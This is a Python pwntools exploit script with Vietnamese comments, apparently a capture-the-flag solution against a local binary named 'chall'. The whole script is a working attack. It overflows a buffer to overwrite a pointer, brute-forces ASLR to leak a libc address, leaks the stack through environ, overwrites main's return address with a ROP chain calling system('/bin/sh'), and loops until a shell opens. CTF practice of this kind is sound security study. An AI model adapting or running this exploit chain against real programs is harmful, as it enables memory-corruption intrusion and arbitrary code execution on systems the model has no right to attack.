from pwn import *

exe = ELF('./src/chall', checksec=False)
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6', checksec=False)

def attempt():
    # context.log_level = 'debug' # Bật lên nếu muốn xem luồng gửi/nhận
    p = process('./src/chall')
    
    try:
        # ==========================================
        # BƯỚC 0: MỒI MALLOC CHO CON TRỎ BIO
        # ==========================================
        p.sendlineafter(b"> ", b"3")
        p.sendafter(b"bio> ", b"dummy")

        # ==========================================
        # BƯỚC 1: LỆCH ASLR & LEAK LIBC
        # ==========================================
        p.sendlineafter(b"> ", b"2")
        payload = b"A" * 24 + b"\xe8\x02"
        p.sendafter(b"share something short:\n", payload)
        
        p.sendlineafter(b"> ", b"4")
        line = p.recvline()
        
        if b"bio: " not in line:
            p.close()
            return False
            
        # Tách lấy chính xác byte của địa chỉ, loại bỏ chữ "bio: " và "\n"
        leak = line.split(b"bio: ", 1)[1]
        if leak.endswith(b"\n"):
            leak = leak[:-1]
            
        if len(leak) > 8 or len(leak) == 0:
            p.close()
            return False
            
        printf_libc = u64(leak.ljust(8, b'\x00'))
        libc.address = printf_libc - libc.sym['printf']
        
        # Nếu Base của Libc không kết thúc bằng 0x000, chứng tỏ leak rác
        if (libc.address & 0xfff) != 0:
            p.close()
            return False
            
        print(f"\n[+] BOOM! VƯỢT ASLR THÀNH CÔNG!")
        print(f"[+] Libc Base: {hex(libc.address)}")
        
        # ==========================================
        # BƯỚC 2: LEAK STACK THÔNG QUA ENVIRON
        # ==========================================
        environ_addr = libc.sym['environ']
        
        p.sendlineafter(b"> ", b"2")
        payload_env = b"A" * 24 + p64(environ_addr) + p64(0x100)
        p.sendafter(b"share something short:\n", payload_env)
        
        p.sendlineafter(b"> ", b"4") 
        line_env = p.recvline()
        
        stack_leak = line_env.split(b"bio: ", 1)[1]
        if stack_leak.endswith(b"\n"):
            stack_leak = stack_leak[:-1]
            
        stack_addr = u64(stack_leak.ljust(8, b'\x00'))
        print(f"[+] Địa chỉ Stack (environ): {hex(stack_addr)}")
        
        # ==========================================
        # BƯỚC 3: GHI ROP CHAIN ĐÈ RETURN ADDRESS CỦA MAIN
        # ==========================================
        # CHÚ Ý: Offset 0x120 có thể khác một chút tuỳ hệ thống của bạn (vd: 0x128, 0x118).
        ret_addr = stack_addr - 0x120 
        print(f"[+] Địa chỉ RIP của main: {hex(ret_addr)}")
        
        p.sendlineafter(b"> ", b"2")
        payload_ret = b"A" * 24 + p64(ret_addr) + p64(0x100)
        p.sendafter(b"share something short:\n", payload_ret)
        
        # Xây dựng ROP gọi thẳng /bin/sh
        rop = ROP(libc)
        rop.raw(rop.find_gadget(['ret'])[0]) # Căn chỉnh 16-byte stack
        rop.system(next(libc.search(b'/bin/sh\x00')))
        
        p.sendlineafter(b"> ", b"3")
        p.sendafter(b"bio> ", rop.chain())
        
        # ==========================================
        # BƯỚC 4: THOÁT MAIN VÀ GET SHELL!
        # ==========================================
        print(f"[+] Kích hoạt Shell!")
        p.sendlineafter(b"> ", b"6") 
        
        p.interactive()
        return True
        
    except (EOFError, ConnectionError):
        p.close()
        return False

# Chạy vòng lặp tự động đập cửa server
c = 1
while True:
    print(f"[*] Đang thử đấm vỡ ASLR lần thứ {c}...", end="\r")
    if attempt():
        break
    c += 1